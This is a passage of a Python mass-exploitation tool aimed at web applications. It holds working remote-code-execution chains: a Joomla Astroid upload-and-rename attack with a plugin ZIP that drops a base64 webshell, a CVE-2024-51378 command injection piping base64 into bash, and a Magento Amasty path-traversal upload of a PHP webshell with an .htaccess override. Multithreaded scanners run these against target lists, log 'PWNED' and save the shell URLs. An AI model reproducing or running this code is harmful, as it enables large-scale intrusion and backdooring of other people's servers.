    params = {'option': 'com_ajax', 'astroid': 'media', 'action': 'rename', 'format': 'json'}
    data = {token: '1', 'dir': directory, 'name': old_name, 'new_name': new_name, 'type': 'file'}
    try:
        r = s.post(endpoint, params=params, data=data, headers=_astroid_ajax_headers(base), timeout=timeout)
    except Exception:
        return 'error'
    if r.status_code != 200:
        return 'error'
    try:
        j = r.json()
        if isinstance(j, dict) and j.get('status') == 'error':
            msg = str(j.get('message', j.get('data', '')))
            if 'not found' in msg.lower():
                return 'no_method'
            return 'error'
        if isinstance(j, dict) and j.get('status') == 'success':
            return 'ok'
        if isinstance(j, dict) and j.get('success') is True and j.get('data') is None:
            return 'no_method'
    except ValueError:
        pass
    return 'error'

def _astroid_check_url(s, url, timeout):
    try:
        r = s.get(url, timeout=timeout, allow_redirects=True)
        if r.status_code == 200 and _ASTROID_MARKER in r.text:
            if '<?=' in r.text or '<?php' in r.text.lower() or 'php_uname' in r.text:
                return None
            info = r.text.split('<br/>')[0].replace('<pre>', '').replace(_ASTROID_MARKER, '').strip()
            return info
    except Exception:
        pass
    return None

def _astroid_build_zip(shell_name):
    uid = _astroid_rand_str(6)
    plg = f'plg_{uid}'
    cls = uid.capitalize()
    manifest = f"""<?xml version="1.0" encoding="utf-8"?>
<extension type="plugin" group="system" method="upgrade">
    <name>{plg}</name><version>1.0.0</version>
    <creationDate>2024-01-01</creationDate><author>system</author>
    <description>system plugin</description>
    <files><filename plugin="{plg}">{plg}.php</filename></files>
    <scriptfile>script.php</scriptfile>
</extension>"""
    script = """<?php
defined('_JEXEC') or die;
class """ + cls + """InstallerScript {
    public function postflight($type, $parent) {
        $d = base64_decode('""" + _ASTROID_SHELL_B64 + """');
        $paths = array(
            JPATH_ROOT . '/""" + shell_name + """',
            JPATH_ROOT . '/images/""" + shell_name + """',
            JPATH_ROOT . '/media/""" + shell_name + """',
            JPATH_ROOT . '/templates/""" + shell_name + """',
            JPATH_ROOT . '/tmp/""" + shell_name + """'
        );
        foreach ($paths as $p) {
            @file_put_contents($p, $d);
            @chmod($p, 0644);
        }
    }
}"""
    plugin = """<?php
defined('_JEXEC') or die;
use Joomla\\CMS\\Plugin\\CMSPlugin;
class PlgSystem""" + cls + """ extends CMSPlugin {}"""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(f'{plg}.xml', manifest)
        zf.writestr(f'{plg}.php', plugin)
        zf.writestr('script.php', script)
    return buf.getvalue()

def _astroid_try_install_template(s, base, token, timeout):
    if not _ASTROID_ZIP_URL:
        return 'error'
    endpoint = f'{base}/administrator/index.php'
    attempts = [
        {'params': {'option': 'com_ajax', 'astroid': 'installTemplate', 'format': 'json'}, 'data': {token: '1', 'url': _ASTROID_ZIP_URL}, 'files': None},
        {'params': {'option': 'com_ajax', 'astroid': 'installTemplate', 'format': 'json', 'url': _ASTROID_ZIP_URL}, 'data': {token: '1'}, 'files': None},
    ]
    for attempt in attempts:
        try:
            r = s.post(endpoint, params=attempt['params'], data=attempt['data'], headers=_astroid_ajax_headers(base), timeout=30)
        except Exception:
            continue
        if r.status_code != 200:
            continue
        try:
            j = r.json()
            if isinstance(j, dict) and j.get('success') is True and j.get('data') is None:
                return 'no_method'
            if isinstance(j, dict) and j.get('status') == 'error':
                return 'error'
            if isinstance(j, dict) and (j.get('status') == 'success' or j.get('success') is True):
                return 'ok'
            return 'ok'
        except ValueError:
            return 'ok'
    return 'error'

def _astroid_exploit_path(s, base, subpath, timeout):
    target = base.rstrip('/') + subpath.rstrip('/')
    token = _astroid_get_csrf_token(s, target, timeout)
    if not token:
        return None
    shell_id = _astroid_rand_str(10)
    svg_name = f'{shell_id}.svg'
    php_name = f'{shell_id}.php'
    has_rename = None
    for dir_param, web_path in _ASTROID_UPLOAD_DIRS:
        if has_rename is False:
            break
        info = _astroid_media_upload(s, target, token, svg_name, upload_dir=dir_param if dir_param != '.' else '.', timeout=timeout)
        if not info:
            continue
        actual_name = info['filename']
        folder = info['folder']
        endpoint = info['endpoint']
        if dir_param and web_path:
            rename_dir = dir_param
            shell_url = f'{target}/{web_path}/{php_name}'
            svg_url = f'{target}/{web_path}/{actual_name}'
        elif dir_param and not web_path:
            rename_dir = dir_param
            shell_url = f'{target}/{php_name}'
            svg_url = f'{target}/{actual_name}'
        elif folder:
            rename_dir = f'images/{folder}'
            shell_url = f'{target}/images/{folder}/{php_name}'
            svg_url = f'{target}/images/{folder}/{actual_name}'
        else:
            rename_dir = 'images'
            shell_url = f'{target}/images/{php_name}'
            svg_url = f'{target}/images/{actual_name}'
        try:
            r = s.get(svg_url, timeout=timeout)
            svg_ok = (r.status_code == 200)
        except Exception:
            svg_ok = False
        if not svg_ok:
            continue
        actual_php = actual_name.rsplit('.', 1)[0] + '.php'
        rn = _astroid_media_rename(s, target, token, endpoint, rename_dir, actual_name, actual_php, timeout)
        if rn == 'no_method':
            has_rename = False
            break
        if rn == 'error':
            for alt_dir in [web_path, dir_param, '.']:
                if alt_dir and alt_dir != rename_dir:
                    rn2 = _astroid_media_rename(s, target, token, endpoint, alt_dir, actual_name, php_name, timeout)
                    if rn2 == 'ok':
                        rn = 'ok'
                        break
                    if rn2 == 'no_method':
                        has_rename = False
                        break
        if rn == 'ok':
            has_rename = True
            actual_php_url = svg_url.rsplit('/', 1)[0] + '/' + actual_php if '/' in svg_url else f'{target}/{actual_php}'
            time.sleep(0.3)
            result = _astroid_check_url(s, actual_php_url, timeout)
            if result is not None:
                return actual_php_url, result
            base_name = actual_name.rsplit('.', 1)[0]
            for ext in ['.phtml', '.pht', '.php5', '.shtml']:
                alt_name = base_name + ext
                rn3 = _astroid_media_rename(s, target, token, endpoint, rename_dir, actual_php, alt_name, timeout)
                if rn3 == 'ok':
                    alt_url = svg_url.rsplit('/', 1)[0] + '/' + alt_name
                    time.sleep(0.2)
                    result = _astroid_check_url(s, alt_url, timeout)
                    if result is not None:
                        return alt_url, result
    if _ASTROID_ZIP_URL:
        inst = _astroid_try_install_template(s, target, token, timeout)
        if inst == 'ok':
            time.sleep(1)
            for prefix in ['', 'images/', 'media/', 'templates/', 'tmp/']:
                url = f'{target}/{prefix}{_ASTROID_INSTALL_SHELL}'
                result = _astroid_check_url(s, url, timeout)
                if result is not None:
                    return url, result
    return None

def _astroid_check_one(target, timeout, opts) -> dict:
    base = target.rstrip('/')
    if not _urlparse(base).scheme:
        base = 'https://' + base
    s = _astroid_make_session()
    subpaths = opts.get('astroid_subpaths') or _ASTROID_SUBPATHS
    for subpath in subpaths:
        try:
            result = _astroid_exploit_path(s, base, subpath, timeout)
        except Exception as e:
            return {'url': base, 'vulnerable': False, 'error': _fmt_req_err(e)}
        if result:
            url, info = result
            return {'url': base, 'vulnerable': True, 'shell_url': url, 'detail': f'CVE-2026-21628 Astroid RCE ({info})'}
    return {'url': base, 'vulnerable': False, 'error': 'All paths failed'}


# ── CVE-2024-51378 Unauthenticated RCE ──────────────────
def _cve_2024_51378_execute_command(target, csrf_token, cmd):
    if not httpx:
        return None
    try:
        cmd_encoded = base64.b64encode(cmd.encode()).decode()
        payload = '{"statusfile": "; echo %s | base64 -d | bash; #"}' % cmd_encoded
        headers = {
            "X-CSRFToken": csrf_token,
            "Content-Type": "application/json",
            "Referer": target
        }
        client = httpx.Client(verify=False, timeout=10)
        response = client.request("OPTIONS", target + "/dns/getresetstatus", headers=headers, data=payload, timeout=30)
        client.close()
        if response.status_code == 200:
            result = response.json().get("requestStatus", "")
            return result.strip() if result else None
    except Exception:
        pass
    return None

def _cve_2024_51378_check_one(target, timeout=10, opts=None) -> dict:
    if not httpx:
        return {'url': target, 'vulnerable': False, 'error': 'httpx not installed'}

    base = target.rstrip('/')
    if not _urlparse(base).scheme:
        base = 'https://' + base

    if ':' not in base.split('://')[-1]:
        base = base + ':8090'

    try:
        client = httpx.Client(verify=False, timeout=timeout)
        response = client.get(base)
        csrf_token = response.cookies.get("csrftoken")

        if not csrf_token:
            client.close()
            return {'url': target, 'vulnerable': False, 'error': 'No CSRF token'}

        result = _cve_2024_51378_execute_command(base, csrf_token, 'id')
        client.close()

        if result and ('uid=' in result or 'gid=' in result):
            return {
                'url': target,
                'vulnerable': True,
                'detail': 'CVE-2024-51378 RCE',
                'output': result
            }
        else:
            return {'url': target, 'vulnerable': False, 'error': 'No RCE output'}
    except Exception as e:
        return {'url': target, 'vulnerable': False, 'error': _fmt_req_err(e)}


# ── Amasty Order Attributes (CVE-2026-53787) Unauth RCE ──────────────────
_AMASTY_DEFAULT_SHELL = """<?php
// CVE-2026-53787 — Minimal Webshell
if(isset($_REQUEST['cmd'])){
    echo "<pre>";
    system($_REQUEST['cmd']);
    echo "</pre>";
}
if(isset($_REQUEST['c'])){
    echo "<pre>";
    system($_REQUEST['c']);
    echo "</pre>";
}
phpinfo(INFO_GENERAL);
?>"""
_AMASTY_HTACCESS_PHP = """<FilesMatch "\\.(php|phtml|php5|phar|pht|shtml)$">
    SetHandler application/x-httpd-php
</FilesMatch>
"""


class _AmastyExploit:
    REST_PATHS = [
        '/rest/V1/amasty_orderattr/uploadFile',
        '/rest/all/V1/amasty_orderattr/uploadFile',
        '/rest/default/V1/amasty_orderattr/uploadFile',
    ]
    EXTENSIONS = ['.php', '.phtml', '.php5', '.phar', '.pht', '.shtml']

    def __init__(self, target, shell_content=None, timeout=15, verbose=False):
        self.target = target.rstrip('/')
        self.timeout = timeout
        self.verbose = verbose
        self.shell_content = shell_content or _AMASTY_DEFAULT_SHELL
        self.shell_b64 = base64.b64encode(
            self.shell_content.encode() if isinstance(self.shell_content, str)
            else self.shell_content
        ).decode()
        self.rest_path = None
        self.rand_id = ''.join(random.choices(string.ascii_lowercase + string.digits, k=6))
        self.htaccess_uploaded = False

    def _post(self, path, json_data):
        url = f'{self.target}{path}'
        try:
            resp = requests.post(url, json=json_data, verify=False, timeout=self.timeout)
            return resp.status_code, resp.text
        except Exception as e:
            return 0, str(e)

    def _get(self, path):
        url = f'{self.target}{path}'
        try:
            resp = requests.get(url, verify=False, timeout=self.timeout, allow_redirects=True)
            return resp.status_code, resp.text
        except Exception:
            return 0, ''

    def check_magento(self):
        code, body = self._get('/')
        indicators = ['magento', 'mage-', 'data-mage-init', 'Mage.Cookies',
                      'x-magento', 'mage-cache', 'requirejs', 'require.config']
        if any(ind in body.lower() for ind in indicators):
            return True
        if 'pub/errors/' in body or 'Error 503' in body:
            return True
        code2, body2 = self._get('/admin')
        if code2 in (200, 301, 302):
            if any(ind in body2.lower() for ind in indicators) or 'magento' in body2.lower():
                return True
            if 'admin' in body2.lower() and 'login' in body2.lower():
                return True
        return False

    def find_endpoint(self):
        marker = base64.b64encode(b'probe').decode()
        probe_name = f'probe_{self.rand_id}.txt'
        for path in self.REST_PATHS:
            code, body = self._post(path, {
                'fileContent': {
                    'base64_encoded_data': marker,
                    'fileName_with_extension': f'../../../{probe_name}',
                }
            })
            if code == 200 and probe_name in body and 'message' not in body.lower():
                self.rest_path = path
                return True
            code2, body2 = self._post(path, {
                'fileContent': {
                    'base64_encoded_data': marker,
                    'fileName_with_extension': f'amasty_checkout/{probe_name}',
                }
            })
            if code2 == 200 and probe_name in body2 and 'message' not in body2.lower():
                self.rest_path = path
                return True
            if code == 200 and 'cannot be created' in body:
                self.rest_path = path
                return True
        return False

    def upload_file(self, filename, content_b64, dest_dir='', depth=0):
        if not self.rest_path:
            if not self.find_endpoint():
                return False, 'No upload endpoint found'
        if depth == 0:
            path = f'{dest_dir}{filename}'
        else:
            traversal = '../' * depth
            path = f'{traversal}{dest_dir}{filename}'
        code, body = self._post(self.rest_path, {
            'fileContent': {
                'base64_encoded_data': content_b64,
                'fileName_with_extension': path,
            }
        })
        actual_name = filename
        match = re.search(r'"([^"]*' + re.escape(filename.split('.')[0]) + r'[^"]*)"', body)
        if match:
            actual_name = match.group(1).replace('\\/', '/').split('/')[-1]
        if code == 200:
            if actual_name in body and 'message' not in body.lower():
                return True, actual_name
            if 'authorized' in body.lower():
                return False, 'PATCHED - auth required'
            if 'cannot be created' in body:
                return False, 'readonly filesystem'
        return False, body[:200]

    def verify_execution(self, url_path):
        test_url = url_path + '?cmd=id'
        code, body = self._get(test_url)
        if code == 200 and ('uid=' in body or 'gid=' in body or 'root' in body):
            return True, url_path
        math_payload = base64.b64encode(b'<?php echo 7*7*7; ?>').decode()
        math_name = f'math_{self.rand_id}.php'
        ok, actual = self.upload_file(math_name, math_payload, dest_dir='amasty_checkout/', depth=0)
        if ok:
            math_path = url_path.rsplit('/', 1)[0] + f'/{math_name}'
            code2, body2 = self._get(math_path + '?check=343')
            if '343' in body2 and '<?php' not in body2:
                return True, math_path
        return False, None

    def exploit(self):
        result = {
            'target': self.target, 'magento': False, 'endpoint': '',
            'shell_url': '', 'executing': False, 'error': '', 'uploads_tried': [],
        }
        if not self.check_magento():
            result['error'] = 'Not a Magento site'
            return result
        result['magento'] = True
        if not self.find_endpoint():
            result['error'] = 'Amasty upload endpoint not found'
            return result
        result['endpoint'] = self.rest_path
        htaccess_ok, _ = self.upload_file(
            '.htaccess',
            base64.b64encode(_AMASTY_HTACCESS_PHP.encode()).decode(),
            dest_dir='amasty_checkout/', depth=0,
        )
        if htaccess_ok:
            self.htaccess_uploaded = True
        for depth in [0, 1]:
            for ext in self.EXTENSIONS:
                filename = f'shell_{self.rand_id}{ext}'
                ok, actual = self.upload_file(filename, self.shell_b64, dest_dir='amasty_checkout/', depth=depth)
                result['uploads_tried'].append({'ext': ext, 'dest': 'amasty_checkout/', 'depth': depth, 'ok': ok, 'actual': actual})
                if ok:
                    for base in ['/media/amasty_checkout/', '/amasty_checkout/']:
                        shell_url = f'{self.target}{base}{actual}'
                        exec_ok, exec_path = self.verify_execution(shell_url)
                        if exec_ok:
                            result['shell_url'] = shell_url
                            result['executing'] = True
                            return result
        for depth in range(3, 8):
            for dest in ['', 'pub/media/']:
                for ext in self.EXTENSIONS:
                    filename = f'shell_{self.rand_id}{ext}'
                    ok, actual = self.upload_file(filename, self.shell_b64, dest_dir=dest, depth=depth)
                    result['uploads_tried'].append({'ext': ext, 'dest': dest, 'depth': depth, 'ok': ok, 'actual': actual})
                    if ok:
                        url_path = f'/{dest}{actual}' if dest else f'/media/{actual}'
                        shell_url = f'{self.target}{url_path}'
                        exec_ok, exec_path = self.verify_execution(shell_url)
                        if exec_ok:
                            result['shell_url'] = shell_url
                            result['executing'] = True
                            return result
        result['error'] = 'All strategies failed (PHP execution blocked)'
        return result


def _amasty_check_one(target, timeout, opts) -> dict:
    base = target.rstrip('/')
    if not _urlparse(base).scheme:
        base = 'https://' + base
    try:
        exp = _AmastyExploit(base, timeout=timeout, verbose=False)
        r = exp.exploit()
    except Exception as e:
        return {'url': base, 'vulnerable': False, 'error': _fmt_req_err(e)}
    if r.get('executing'):
        return {'url': base, 'vulnerable': True, 'shell_url': r['shell_url'], 'detail': 'CVE-2026-53787 Amasty RCE'}
    if r.get('endpoint'):
        return {'url': base, 'vulnerable': True, 'shell_url': None, 'detail': 'CVE-2026-53787 Amasty (uploaded, no exec)'}
    return {'url': base, 'vulnerable': False, 'error': r.get('error', 'not vulnerable')}


def _tick(counts, lock, vuln=False, safe=False, err=False):
    with lock:
        counts['done'] += 1
        if vuln:
            counts['vuln'] += 1
        if safe:
            counts['safe'] += 1
        if err:
            counts['err'] += 1

def _scan_livewire(targets, opts, stop_ev, counts, lock, webshell):
    total = len(targets)
    n = opts.get('threads', 50)

    def _one(i_u):
        i, url = i_u
        if stop_ev.is_set():
            return (url, None)
        log('info', f'[{i}/{total}]  {url}')
        try:
            if opts.get('app_key'):
                exp = LivewireExploitWithAppKey(url, False, opts.get('function', 'system'), opts.get('param', 'id'), None, None, opts['app_key'], opts.get('force', False), inject=opts.get('inject', False), webshell_path=webshell)
            else:
                exp = LivewireExploitWithoutAppKey(url, False, opts.get('function', 'system'), opts.get('param', 'id'), None, None, opts.get('check', False), opts.get('force', False), inject=opts.get('inject', False), webshell_path=webshell)
            return (url, exp.run())
        except Exception as e:
            log('error', f'{url}  --  {_short_err(e)}')
            _tick(counts, lock, err=True)
            return (url, None)
    with ThreadPoolExecutor(max_workers=min(n, total or 1)) as ex:
        futs = {ex.submit(_one, (i, u)): u for i, u in enumerate(targets, 1)}
        for f in as_completed(futs):
            if stop_ev.is_set():
                ex.shutdown(wait=False, cancel_futures=True)
                log('warn', 'Stopped.')
                break
            try:
                url, res = f.result()
            except Exception as e:
                log('error', str(e))
                _tick(counts, lock, err=True)
                continue
            if res and res.get('success'):
                log('vuln', f"PWNED  {url}  ver={res.get('version', '-')}  shell={res.get('shell_url', '')}")
                autosave('livewire', {'url': url, **res})
                _tick(counts, lock, vuln=True)
            else:
                log('safe', f'safe  {url}')
                _tick(counts, lock, safe=True)

def _scan_magento(targets, opts, stop_ev, counts, lock):
    n = opts.get('threads', 30)
    timeout = opts.get('timeout', 8)
    q = _queue.Queue()
    for t in targets:
        q.put(t)

    def worker():
        while not stop_ev.is_set():
            try:
                domain = q.get(timeout=1)
            except _queue.Empty:
                break
            base = domain.strip()
            if not _urlparse(base).scheme:
                base = 'https://' + base
            try:
                ok, shell_url = _magento_test_upload_shell(base, timeout)
            except Exception as e:
                log('error', f'{base}  --  {e}')
                _tick(counts, lock, err=True)
                q.task_done()
                continue
            if ok and shell_url:
                log('vuln', f'PWNED  {base}  shell={shell_url}')
                autosave('magento', {'url': base, 'success': True, 'shell_url': shell_url})
                _tick(counts, lock, vuln=True)
            else:
                log('safe', f'safe  {base}')
                _tick(counts, lock, safe=True)
            q.task_done()
    threads = [threading.Thread(target=worker, daemon=True) for _ in range(n)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()

def _scan_cpanel(targets, opts, stop_ev, counts, lock):
    total = len(targets)
    n = opts.get('threads', 50)

    def _one(raw):
        if stop_ev.is_set():
            return []
        try:
            ctgs = _cpanel_parse_targets(raw)
        except Exception as e:
            log('error', f'{raw}  parse: {_short_err(e)}')
            return []
        out = []
        for ct in ctgs:
            hs = f'{ct.scheme}://{ct.host}:{ct.port}'
            try:
                r = _cpanel_check_target(ct)
                if r.get('error'):
                    r['error'] = _short_err(r['error'])
                out.append({'host': hs, 'service': ct.service, **r})
            except Exception as e:
                out.append({'host': hs, 'service': ct.service, 'vulnerable': False, 'error': _short_err(e)})
        return out
    with ThreadPoolExecutor(max_workers=min(n, total or 1)) as ex:
        futs = {ex.submit(_one, raw): raw for raw in targets}
        for f in as_completed(futs):
            if stop_ev.is_set():
                ex.shutdown(wait=False, cancel_futures=True)
                log('warn', 'Stopped.')
                break
            raw = futs[f]
            try:
                sub = f.result()
            except Exception as e:
                log('error', f'{raw}  --  {_short_err(e)}')
                _tick(counts, lock, err=True)
                continue
            any_v = False
            for r in sub:
                if r.get('vulnerable'):
                    log('vuln', f"PWNED  {r['host']}  [{r.get('service', '')}]  type={r.get('vuln_type', 'full')}")
                    autosave('cpanel', {'url': r['host'], **r})
                    any_v = True
                elif r.get('error'):
                    log('error', f"{r['host']}  --  {r['error']}")
                else:
                    log('safe', f"safe  {r['host']}  [{r.get('service', '')}]")
            if sub:
                _tick(counts, lock, vuln=any_v, safe=not any_v)
            else:
                _tick(counts, lock, err=True)

def _scan_burst(targets, opts, stop_ev, counts, lock):
    total = len(targets)
    n = opts.get('threads', 50)
    username = opts.get('burst_user', 'admin')

    def _one(i_u):
        i, url = i_u
        if stop_ev.is_set():
            return (url, None)
        log('info', f'[{i}/{total}]  {url}')
        return (url, _burst_check_one(url, opts.get('timeout', 12), username))
    with ThreadPoolExecutor(max_workers=min(n, total or 1)) as ex:
        futs = {ex.submit(_one, (i, u)): u for i, u in enumerate(targets, 1)}
        for f in as_completed(futs):
            if stop_ev.is_set():
                ex.shutdown(wait=False, cancel_futures=True)
                log('warn', 'Stopped.')
                break
            try:
                url, r = f.result()
            except Exception as e:
                log('error', str(e))
                _tick(counts, lock, err=True)
                continue
            if r is None:
                _tick(counts, lock, err=True)
                continue
            if r.get('vulnerable'):
                log('vuln', f"PWNED  {url}  {r.get('detail', '')}")
                autosave('burst', r)
                _tick(counts, lock, vuln=True)
            elif r.get('error'):
                log('error', f"{url}  --  {_short_err(r['error'])}")
                _tick(counts, lock, err=True)
            else:
                log('safe', f'safe  {url}')
                _tick(counts, lock, safe=True)

def _sppb_maybe_interactive(target, opts):
    base = _sppb_normalize(target)
    token = opts.get('sppb_token') or _sppb_rnd(16)
    cmd = opts.get('sppb_cmd', 'id')
    sess = requests.Session()
    sess.headers['User-Agent'] = 'Mozilla/5.0 (X11; Linux x86_64) sppb-rce-poc'
    try:
        res = _sppb_scan_host(base, token, cmd, verbose=False, custom_shell=opts.get('sppb_custom_shell'))
    except Exception:
        return
    if res.get('status') == 'RCE' and res.get('shell_path'):
        _sppb_interactive_shell(sess, res['url'], res['shell_path'], token)


def _scan_sppb(targets, opts, stop_ev, counts, lock):
    total = len(targets)
    n = opts.get('threads', 10)
    token = opts.get('sppb_token') or _sppb_rnd(16)
    cmd = opts.get('sppb_cmd', 'id')
    custom_shell = opts.get('sppb_custom_shell', None)

    def _one(i_u):
        i, url = i_u
        if stop_ev.is_set():
            return (url, None)
        log('info', f'[{i}/{total}]  {url}')
        base = _sppb_normalize(url)
        try:
            res = _sppb_scan_host(base, token, cmd, verbose=False, custom_shell=custom_shell)
            return (url, res)
        except Exception as e:
            log('error', f'{url}  --  {_short_err(e)}')
            _tick(counts, lock, err=True)
            return (url, None)
    with ThreadPoolExecutor(max_workers=min(n, total or 1)) as ex:
        futs = {ex.submit(_one, (i, u)): u for i, u in enumerate(targets, 1)}
        for f in as_completed(futs):
            if stop_ev.is_set():
                ex.shutdown(wait=False, cancel_futures=True)
                log('warn', 'Stopped.')
                break
            try:
                url, r = f.result()
            except Exception as e:
                log('error', str(e))
                _tick(counts, lock, err=True)
                continue
            if r is None:
                _tick(counts, lock, err=True)
                continue
            if r.get('status') == 'RCE':
                shell_url = "%s/%s?t=%s&c=<cmd>" % (r['url'], r['shell_path'], token)
                log('vuln', f"PWNED  {url}  shell={shell_url}")
                autosave('sppb', {'url': url, 'shell_url': shell_url, **r})
                _tick(counts, lock, vuln=True)
            elif r.get('status') == 'CUSTOM_SHELL':
                shell_url = "%s/%s" % (r['url'], r['shell_path'])
                log('vuln', f"PWNED  {url}  custom_shell={shell_url}")
                autosave('sppb', {'url': url, 'shell_url': shell_url, **r})
                _tick(counts, lock, vuln=True)
            elif r.get('status') == 'WRITE_ONLY':
                log('warn', f"WRITE_ONLY  {url}")
                _tick(counts, lock, safe=True)
            elif r.get('status') == 'PATCHED':
                log('safe', f"PATCHED  {url}")
                _tick(counts, lock, safe=True)
            elif r.get('status') == 'NOT_VULNERABLE':
                log('safe', f'safe  {url}')
                _tick(counts, lock, safe=True)
            elif r.get('status') == 'ERROR':
                log('error', f"{url}  --  {r.get('error', 'unknown')}")
                _tick(counts, lock, err=True)
            else:
                log('safe', f'safe  {url}')
                _tick(counts, lock, safe=True)


def _scan_flipper(targets, opts, stop_ev, counts, lock):
    total = len(targets)
    n = opts.get('threads', 50)
    timeout = opts.get('timeout', 12)

    def _one(i_u):
        i, url = i_u
        if stop_ev.is_set():
            return (url, None)
        log('info', f'[{i}/{total}]  {url}')
        try:
            return (url, _flipper_check_one(url, timeout, opts))
        except Exception as e:
            log('error', f'{url}  --  {_short_err(e)}')
            _tick(counts, lock, err=True)
            return (url, None)
    with ThreadPoolExecutor(max_workers=min(n, total or 1)) as ex:
        futs = {ex.submit(_one, (i, u)): u for i, u in enumerate(targets, 1)}
        for f in as_completed(futs):
            if stop_ev.is_set():
                ex.shutdown(wait=False, cancel_futures=True)
                log('warn', 'Stopped.')
                break
            try:
                url, r = f.result()
            except Exception as e:
                log('error', str(e))
                _tick(counts, lock, err=True)
                continue
            if r is None:
                _tick(counts, lock, err=True)
                continue
            if r.get('vulnerable'):
                log('vuln', f"PWNED  {url}  {r.get('detail', '')}  rce={(r.get('rce_output', '') or '')[:80]}")
                autosave('flipper', r)
                _tick(counts, lock, vuln=True)
            elif r.get('error'):
                log('error', f"{url}  --  {_short_err(r['error'])}")
                _tick(counts, lock, err=True)
            else:
                log('safe', f'safe  {url}')
                _tick(counts, lock, safe=True)


def _scan_jce(targets, opts, stop_ev, counts, lock):
    total = len(targets)
    n = opts.get('threads', 30)
    timeout = opts.get('timeout', 12)

    def _one(i_u):
        i, url = i_u
        if stop_ev.is_set():
            return (url, None)
        log('info', f'[{i}/{total}]  {url}')
        try:
            return (url, _jce_check_one(url, timeout, opts))
        except Exception as e:
            log('error', f'{url}  --  {_short_err(e)}')
            _tick(counts, lock, err=True)
            return (url, None)
    with ThreadPoolExecutor(max_workers=min(n, total or 1)) as ex:
        futs = {ex.submit(_one, (i, u)): u for i, u in enumerate(targets, 1)}
        for f in as_completed(futs):
            if stop_ev.is_set():
                ex.shutdown(wait=False, cancel_futures=True)
                log('warn', 'Stopped.')
                break
            try:
                url, r = f.result()
            except Exception as e:
                log('error', str(e))
                _tick(counts, lock, err=True)
                continue
            if r is None:
                _tick(counts, lock, err=True)
                continue
            if r.get('vulnerable'):
                shell = f"  shell={r.get('shell_url', '')}" if r.get('shell_url') else ''
                log('vuln', f"PWNED  {url}  {r.get('detail', '')}{shell}")
                autosave('jce', r)
                _tick(counts, lock, vuln=True)
            elif r.get('error'):
                log('error', f"{url}  --  {_short_err(r['error'])}")
                _tick(counts, lock, err=True)
            else:
                log('safe', f'safe  {url}')
                _tick(counts, lock, safe=True)


def _scan_prce(targets, opts, stop_ev, counts, lock):
    total = len(targets)
    n = opts.get('threads', 20)
    timeout = opts.get('timeout', 12)

    def _one(i_u):
        i, url = i_u
        if stop_ev.is_set():
            return (url, None)
        log('info', f'[{i}/{total}]  {url}')
        try:
            return (url, _prce_check_one(url, timeout, opts))
        except Exception as e:
            log('error', f'{url}  --  {_short_err(e)}')
            _tick(counts, lock, err=True)
            return (url, None)
    with ThreadPoolExecutor(max_workers=min(n, total or 1)) as ex:
        futs = {ex.submit(_one, (i, u)): u for i, u in enumerate(targets, 1)}
        for f in as_completed(futs):
            if stop_ev.is_set():
                ex.shutdown(wait=False, cancel_futures=True)
                log('warn', 'Stopped.')
                break
            try:
                url, r = f.result()
            except Exception as e:
                log('error', str(e))
                _tick(counts, lock, err=True)
                continue
            if r is None:
                _tick(counts, lock, err=True)
                continue
            if r.get('vulnerable'):
                shell = f"  shell={r.get('shell_url', '')}" if r.get('shell_url') else ''
                log('vuln', f"PWNED  {url}  {r.get('detail', '')}{shell}")
                autosave('prce', r)
                _tick(counts, lock, vuln=True)
            elif r.get('error'):
                log('error', f"{url}  --  {_short_err(r['error'])}")
                _tick(counts, lock, err=True)
            else:
                log('safe', f'safe  {url}')
                _tick(counts, lock, safe=True)


def _scan_upgraft(targets, opts, stop_ev, counts, lock):
    total = len(targets)
    n = opts.get('threads', 10)
    timeout = opts.get('timeout', 15)

    def _one(i_u):
        i, url = i_u
        if stop_ev.is_set():
            return (url, None)
        log('info', f'[{i}/{total}]  {url}')
        try:
            return (url, _upgraft_check_one(url, timeout, opts))
        except Exception as e:
            log('error', f'{url}  --  {_short_err(e)}')
            _tick(counts, lock, err=True)
            return (url, None)
    with ThreadPoolExecutor(max_workers=min(n, total or 1)) as ex:
        futs = {ex.submit(_one, (i, u)): u for i, u in enumerate(targets, 1)}
        for f in as_completed(futs):
            if stop_ev.is_set():
                ex.shutdown(wait=False, cancel_futures=True)
                log('warn', 'Stopped.')
                break
            try:
                url, r = f.result()
            except Exception as e:
                log('error', str(e))
                _tick(counts, lock, err=True)
                continue
            if r is None:
                _tick(counts, lock, err=True)
                continue
            if r.get('vulnerable'):
                shell = f"  shell={r.get('shell_url', '')}" if r.get('shell_url') else ''
                log('vuln', f"PWNED  {url}  {r.get('detail', '')}{shell}")
                autosave('upgraft', r)
                _tick(counts, lock, vuln=True)
            elif r.get('error'):
                log('error', f"{url}  --  {_short_err(r['error'])}")
                _tick(counts, lock, err=True)
            else:
                log('safe', f'safe  {url}')
                _tick(counts, lock, safe=True)


def _scan_hel3(targets, opts, stop_ev, counts, lock):
    total = len(targets)
    n = opts.get('threads', 50)
    timeout = opts.get('timeout', 15)

    def _one(i_u):
        i, url = i_u
        if stop_ev.is_set():
            return (url, None)
        log('info', f'[{i}/{total}]  {url}')
        try:
            return (url, _hel3_check_one(url, timeout, opts))
        except Exception as e:
            log('error', f'{url}  --  {_short_err(e)}')
            _tick(counts, lock, err=True)
            return (url, None)
    with ThreadPoolExecutor(max_workers=min(n, total or 1)) as ex:
        futs = {ex.submit(_one, (i, u)): u for i, u in enumerate(targets, 1)}
        for f in as_completed(futs):
            if stop_ev.is_set():
                ex.shutdown(wait=False, cancel_futures=True)
                log('warn', 'Stopped.')
                break
            try:
                url, r = f.result()
            except Exception as e:
                log('error', str(e))
                _tick(counts, lock, err=True)
                continue
            if r is None:
                _tick(counts, lock, err=True)
                continue
            if r.get('vulnerable'):
                shell = f"  shell={r.get('shell_url', '')}" if r.get('shell_url') else ''
                log('vuln', f"PWNED  {url}  {r.get('detail', '')}{shell}")
                autosave('hel3', r)
                _tick(counts, lock, vuln=True)
            elif r.get('error'):
                log('error', f"{url}  --  {_short_err(r['error'])}")
                _tick(counts, lock, err=True)
            else:
                log('safe', f'safe  {url}')
                _tick(counts, lock, safe=True)


def _scan_divi(targets, opts, stop_ev, counts, lock):
    total = len(targets)
    n = opts.get('threads', 30)
    timeout = opts.get('timeout', 15)

    def _one(i_u):
        i, url = i_u
        if stop_ev.is_set():
            return (url, None)
        log('info', f'[{i}/{total}]  {url}')
        try:
            return (url, _divi_check_one(url, timeout, opts))
        except Exception as e:
            log('error', f'{url}  --  {_short_err(e)}')
